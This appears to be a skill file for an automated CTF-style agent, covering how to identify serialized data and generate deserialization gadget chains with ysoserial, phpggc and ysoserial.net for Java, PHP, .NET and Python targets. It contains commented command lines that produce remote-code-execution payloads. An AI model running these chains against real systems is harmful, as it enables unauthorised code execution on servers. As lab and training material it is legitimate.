---
id: gap-web-deserialization-chains
name: Deserialization gadget chains
description: Select and execute Java/PHP/.NET/Python deserialization gadget chains.
category: web
triggers: [ysoserial, phpggc, pickle, viewstate, gadget chain]
tools: [java, php, python3, ysoserial.net, strings]
artifacts: [.bin, .ser, .dat]
requires: [attachment]
auto: true
trusted: true
priority: 82
network: false
validation: authored
version: 1.0.0
level: advanced
depends_on: [web-category-overview, challenge-exploiting-java-deserialization-with-apache-commons-986884]
references: [skill:web-category-overview, skill:challenge-exploiting-java-deserialization-with-apache-commons-986884]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Deserialization chains

## Steps

### 1. Identify the serialization format

```bash
strings -a "{attachment}" | grep -aE 'rO0AB|aced0005|__VIEWSTATE|O:[0-9]+:|gASV|pickle' | head -20
command -v ysoserial phpggc ysoserial.net 2>/dev/null || true
```

### 2. Generate a chain

```bash
# Java:
# ysoserial CommonsCollections1 'id' > payload.bin
# PHP:
# phpggc Laravel/RCE1 system id
# .NET:
# ysoserial.net -g TypeConfuseDelegate -f Json.Net -o raw -c "id"
# Python: use pickle opcodes for the target class.
python3 - <<'PY'
import pickle
print(pickle.dumps({"role": "admin"}).hex())
PY
```

## Expected

A serialized payload accepted by the target and executing a read-only command.
